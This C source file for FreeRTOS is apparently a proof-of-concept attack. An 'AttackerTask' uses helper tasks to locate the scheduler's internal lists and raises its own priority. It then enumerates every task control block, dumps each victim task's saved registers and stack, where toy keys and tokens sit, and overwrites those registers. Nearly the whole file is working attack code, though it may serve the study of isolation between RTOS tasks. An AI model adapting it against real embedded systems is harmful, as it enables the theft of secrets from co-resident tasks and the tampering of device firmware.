#include "FreeRTOS.h"
#include "task.h"
#include "list.h"
#include "uart.h"

#define mainTASK_PRIORITY        ( tskIDLE_PRIORITY + 2 )
#define attacker_priority        ( configMAX_PRIORITIES - 2 )
#define ATTACKER_SCAN_PRIORITY   ( configMAX_PRIORITIES - 1 )
#define MAX_NUM_OF_TASKS         20
#define STACK_DUMP_WORDS         64

typedef struct AttackTCB
    {
        volatile StackType_t *pxTopOfStack;

        #if ( portUSING_MPU_WRAPPERS == 1 )
            xMPU_SETTINGS xMPUSettings;
        #endif

        #if ( configUSE_CORE_AFFINITY == 1 ) && ( configNUMBER_OF_CORES > 1 )
            UBaseType_t uxCoreAffinityMask;
        #endif

            ListItem_t xStateListItem;
            ListItem_t xEventListItem;
            UBaseType_t uxPriority;
            StackType_t *pxStack;

        #if ( configNUMBER_OF_CORES > 1 )
            volatile BaseType_t xTaskRunState;
            UBaseType_t uxTaskAttributes;
        #endif

            char pcTaskName[ configMAX_TASK_NAME_LEN ];
        } AttackTCB_t;

typedef struct
    {
        AttackTCB_t *pxTCB;
        const char *pcListName;
    } DiscoveredTask_t;

// Task functions 
void vTaskFunction(void *pvParameters);
void vTaskFunction_2(void *pvParameters);
void vTaskAttack(void *pvParameters);

// attack utilities 
void fake_delay_task(void *pvParameters);
void fake_overflow_delay_task(void *pvParameters);
void fake_suspend_task(void *pvParameters);
void vCryptoTask(void *pvParameters);
void vSensorTask(void *pvParameters);
void vBootTask(void *pvParameters);
void vDeepSleepTask(void *pvParameters);
void vDebugTask(void *pvParameters);



static void add_discovered_task(DiscoveredTask_t * discovered_TCBs_array, UBaseType_t *task_counter, AttackTCB_t * discovered_tcb, const char * list_name );
static void scan_list(List_t *list, DiscoveredTask_t * discovered_TCBs_array, UBaseType_t *task_counter, const char * list_name);
static void print_task_array(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter);
void TCB_array_stack_dump(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter);
void TCB_array_tamper_stack(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter);


TaskHandle_t my_handler;

int main(int argc, char **argv)
{
    (void) argc;
    (void) argv;

    UART_init();

    xTaskCreate(vCryptoTask, 
                "CryptoWorker", 
                configMINIMAL_STACK_SIZE, 
                NULL, 
                mainTASK_PRIORITY, 
                NULL);

    xTaskCreate(vSensorTask, 
                "SensorMon", 
                configMINIMAL_STACK_SIZE, 
                NULL, 
                mainTASK_PRIORITY, 
                NULL);
        
    xTaskCreate(vBootTask, 
                "BootInit", 
                configMINIMAL_STACK_SIZE, 
                NULL, 
                mainTASK_PRIORITY, 
                NULL);
    
    xTaskCreate(vDeepSleepTask, 
                "DeepSleep", 
                configMINIMAL_STACK_SIZE, 
                NULL, 
                mainTASK_PRIORITY, 
                NULL);
        
    xTaskCreate(vDebugTask, 
                "DebugIdle", 
                configMINIMAL_STACK_SIZE, 
                NULL, 
                mainTASK_PRIORITY, 
                NULL);

    xTaskCreate(vTaskAttack,
                "AttackerTask",
                configMINIMAL_STACK_SIZE + 512,
                NULL,
                mainTASK_PRIORITY,
                &my_handler);

    vTaskStartScheduler();

    for (;;);
}

//---------------------------------------------
//--------  ATTACKER TASK ---------------------
//---------------------------------------------
void vTaskAttack(void *pvParameters)
{
    (void) pvParameters;

    TaskHandle_t hDelayProbe;
    TaskHandle_t hOverflowDelayProbe;
    TaskHandle_t hSuspendProbe;

    UBaseType_t task_counter = 0;

    DiscoveredTask_t discovered_TCBs_array[MAX_NUM_OF_TASKS] = { 0 };

    /*
     * Attacker-created helper task.
     *
     * Toy role:
     * prepares telemetry data, then blocks.
     *
     * RTOS property:
     * goes to normal delayed list.
     */
    xTaskCreate(
        fake_delay_task,
        "DelayProbe",
        1024,
        NULL,
        attacker_priority,
        &hDelayProbe
    );

    /*
     * Attacker-created helper task.
     *
     * Toy role:
     * prepares archive/logging metadata, then blocks with overflow delay.
     *
     * RTOS property:
     * goes to overflow delayed list.
     */
    xTaskCreate(
        fake_overflow_delay_task,
        "OverflowProbe",
        1024,
        NULL,
        attacker_priority,
        &hOverflowDelayProbe
    );

    /*
     * Attacker-created helper task.
     *
     * Toy role:
     * initializes maintenance/calibration state.
     *
     * RTOS property:
     * attacker later moves it into suspended list.
     */
    xTaskCreate(
        fake_suspend_task,
        "SuspendProbe",
        1024,
        NULL,
        attacker_priority,
        &hSuspendProbe
    );

    /*
     * Give the attacker-created helper tasks time to run first.
     *
     * DelayProbe should block itself.
     * OverflowProbe should block itself.
     * SuspendProbe should initialize, then block.
     */
    vTaskDelay(2);

    /*
     * Now force SuspendProbe into the suspended list.
     */
    vTaskSuspend(hSuspendProbe);

    /*
     * Become highest priority before scanning scheduler lists.
     */
    vTaskPrioritySet(NULL, ATTACKER_SCAN_PRIORITY);

    taskENTER_CRITICAL();

    AttackTCB_t *delay_tcb    = (AttackTCB_t *) hDelayProbe;
    AttackTCB_t *overflow_tcb = (AttackTCB_t *) hOverflowDelayProbe;
    AttackTCB_t *suspend_tcb  = (AttackTCB_t *) hSuspendProbe;
    AttackTCB_t *attacker_tcb = (AttackTCB_t *) my_handler;

    List_t *normal_delay_list   = delay_tcb->xStateListItem.pxContainer;
    List_t *overflow_delay_list = overflow_tcb->xStateListItem.pxContainer;
    List_t *suspended_list      = suspend_tcb->xStateListItem.pxContainer;

    List_t *my_ready_list = attacker_tcb->xStateListItem.pxContainer;

    /*
     * Find base of FreeRTOS ready-list array.
     */
    List_t *ready_base = my_ready_list - attacker_tcb->uxPriority;

    for (UBaseType_t p = 0; p < configMAX_PRIORITIES; p++)
    {
        scan_list(
            &ready_base[p],
            discovered_TCBs_array,
            &task_counter,
            "READY"
        );
    }

    scan_list(
        normal_delay_list,
        discovered_TCBs_array,
        &task_counter,
        "DELAYED"
    );

    scan_list(
        overflow_delay_list,
        discovered_TCBs_array,
        &task_counter,
        "OVERFLOW_DELAYED"
    );

    scan_list(
        suspended_list,
        discovered_TCBs_array,
        &task_counter,
        "SUSPENDED"
    );

    taskEXIT_CRITICAL();

//    print_task_array(discovered_TCBs_array, task_counter);

    UART_printf("STACK DUMP: before tampering\n");
    TCB_array_stack_dump(discovered_TCBs_array, task_counter);
    
    TCB_array_tamper_stack(discovered_TCBs_array, task_counter);
    vTaskDelay(pdMS_TO_TICKS(1000));
    UART_printf("STACK DUMP: after tampering\n");
    TCB_array_stack_dump(discovered_TCBs_array, task_counter);

    for (;;)
    {
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}
//---------------------------------------------
//--------  UTIL FUNCTIONS --------------------
//---------------------------------------------
void TCB_array_tamper_stack(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter){
    if (discovered_TCBs_array == NULL || task_counter == 0) {
        return;
    }
    for (UBaseType_t task_idx = 0; task_idx < task_counter; task_idx++) {
            
        // Extract the exact pxTopOfStack pointer from the target TCB
        AttackTCB_t *target_TCB = discovered_TCBs_array[task_idx].pxTCB;
        uint32_t *target_stack_ptr = (uint32_t *)(*(uint32_t *)target_TCB);

        // tamper with the target's local register values
        for (uint32_t i = 0; i < 8; i++) {
            *(target_stack_ptr + i) = 0xaaaaaaaa;
        }
    }
}

void TCB_array_stack_dump(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter) {
    
    if (discovered_TCBs_array == NULL || task_counter == 0) {
        return;
    }

    const char *reg_names[16] = {
        "R4", "R5", "R6", "R7", "R8", "R9", "R10", "R11", 
        "R0", "R1", "R2", "R3", "R12", "LR", "PC", "xPSR"
    };

    UART_printf("\n========== BEGIN MASS STACK DUMP ==========\n");

    for (UBaseType_t task_idx = 0; task_idx < task_counter; task_idx++) {
        
        // Extract the exact pxTopOfStack pointer from the target TCB
        AttackTCB_t *target_TCB = discovered_TCBs_array[task_idx].pxTCB;
        uint32_t *target_stack_ptr = (uint32_t *)(*(uint32_t *)target_TCB);

        UART_printf("\n--- TARGET: %s ---\n", discovered_TCBs_array[task_idx].pcListName);

        // Sweep the target's stack frame
        for (uint32_t i = 0; i < configMINIMAL_STACK_SIZE; i++) {
            
            uint32_t memory_value = target_stack_ptr[i];
            
            if (i < 16) {
                // The first 16 words are the CPU registers
                UART_printf("[0x%x] %s : 0x%x\n", (unsigned int)&target_stack_ptr[i], reg_names[i], memory_value);
            } else {
                // The rest of the stack holds the local variables, call history, TCB metadata ...
                UART_printf("[0x%x] DATA : 0x%x\n", (unsigned int)&target_stack_ptr[i], memory_value);
            }
        }
        UART_printf("--- END DUMP: %s ---\n", discovered_TCBs_array[task_idx].pcListName);
    }
    UART_printf("\n========== MASS STACK DUMP COMPLETE ==========\n");
}

static void add_discovered_task(DiscoveredTask_t * discovered_TCBs_array, UBaseType_t *task_counter, AttackTCB_t * discovered_tcb, const char * list_name ){
    for(UBaseType_t i = 0; i < *task_counter; i++){
		if (discovered_TCBs_array[i].pxTCB == discovered_tcb){
			return;
		}
	}
    discovered_TCBs_array[*task_counter].pxTCB = discovered_tcb;
    discovered_TCBs_array[*task_counter].pcListName = list_name;
    (*task_counter)++;
}

static void scan_list(List_t *list, DiscoveredTask_t * discovered_TCBs_array, UBaseType_t *task_counter, const char * list_name)
{
    
    if ((list == NULL) || (list->uxNumberOfItems == 0) || (*task_counter == MAX_NUM_OF_TASKS))
    {
        return;
    }

    UBaseType_t i = 0;
    ListItem_t currentItem = *(list->xListEnd.pxNext);

    while((i < list->uxNumberOfItems) && (*task_counter < MAX_NUM_OF_TASKS)){
            add_discovered_task(discovered_TCBs_array, task_counter, currentItem.pvOwner, list_name);
		i++;
        currentItem = *(currentItem.pxNext);
    }
}

static void print_task_array(DiscoveredTask_t *discovered_TCBs_array, UBaseType_t task_counter){
	
	for (UBaseType_t i = 0; i < task_counter; i++){
		UART_printf("task=%s priority=%u stack_top=%p from %s\n",
               discovered_TCBs_array[i].pxTCB->pcTaskName,
               (unsigned) discovered_TCBs_array[i].pxTCB->uxPriority,
               (void *) discovered_TCBs_array[i].pxTCB->pxTopOfStack, discovered_TCBs_array[i].pcListName);
	}
}

// --------------------------------------
// --------  ATTACKER FUNCTIONS ----------
// --------------------------------------

void fake_delay_task(void *pvParameters) {

	(void) pvParameters;
	vTaskDelay(portMAX_DELAY);

    for (;;) {
    }
}

void fake_overflow_delay_task(void *pvParameters)
{
    TickType_t now;
    TickType_t maxTick;
    TickType_t overflowDelay;

    /*
     * Wait until now > 2 so the computed delay is not 0
     * and not exactly portMAX_DELAY.
     */
    do
    {
        now = xTaskGetTickCount();

        if (now <= 2)
        {
            vTaskDelay(1);
        }
    } while (now <= 2);

    /*
     * Maximum TickType_t value:
     * 16-bit ticks: 0xFFFF
     * 32-bit ticks: 0xFFFFFFFF
     */
    maxTick = (TickType_t) ~(TickType_t) 0;

    /*
     * Choose a delay that causes:
     * 
     *     now + overflowDelay
     *
     * to wrap around to 1.
     *
     * Example with 16-bit ticks:
     *     maxTick = 65535
     *     now = 100
     *     overflowDelay = 65535 - 100 + 2 = 65437
     *     wake tick = 100 + 65437 = 65537 -> wraps to 1
     *
     * Since 1 < now, FreeRTOS classifies it as an overflow delayed task.
     */
    overflowDelay = (TickType_t)(maxTick - now + 2U);

    vTaskDelay(overflowDelay);

    for (;;)
    {
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

void fake_suspend_task(void *arg)
{
    for (;;)
    {
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

// --------------------------------------
// --------  TASK FUNCTIONS -------------
// --------------------------------------

void vCryptoTask(void *pvParameters) {
    (void) pvParameters;
    volatile uint32_t aes_key = 0xDEADC0DE;
    volatile uint32_t hash = 0;

    for (;;) {
        hash ^= aes_key;
        taskYIELD(); // Will stay in READY list
    }
}

void vSensorTask(void *pvParameters) {
    (void) pvParameters;
    volatile char sensor_token[16] = "TOKEN_84729!";
    volatile uint32_t reading = 0;

    for (;;) {
        reading++;
        sensor_token[0] ^= (char)reading;
        vTaskDelay(pdMS_TO_TICKS(2000));
    }
}

void vBootTask(void *pvParameters) {
    (void) pvParameters;
    volatile uint32_t secure_boot = 0xCAFEBABE;
    volatile uint32_t step = 0;

    for(int i = 0; i < 5; i++) {
        step++;
    }

    if (step == 5) {
        secure_boot = 0x00000000;
    }

    vTaskSuspend(NULL); // Moves to SUSPENDED list forever
    for (;;);
}


void vDeepSleepTask(void *pvParameters) {
    (void) pvParameters;
    volatile uint32_t hibernation_key = 0x8899AABB;
    
    TickType_t now;
    TickType_t maxTick;
    TickType_t overflowDelay;

    do {
        now = xTaskGetTickCount();
        if (now <= 2) {
            vTaskDelay(1);
        }
    } while (now <= 2);

    maxTick = (TickType_t) ~(TickType_t) 0;
    overflowDelay = (TickType_t)(maxTick - now + 2U);
    vTaskDelay(overflowDelay); // Move to overflow delay list

    for (;;) {
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}

void vDebugTask(void *pvParameters) {
    (void) pvParameters;
    volatile uint32_t debug_secret = 0x11223344;
    volatile uint32_t active_flag = 1;

    vTaskSuspend(NULL); // Suspend immediately

    for (;;) {
        active_flag ^= debug_secret;
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
}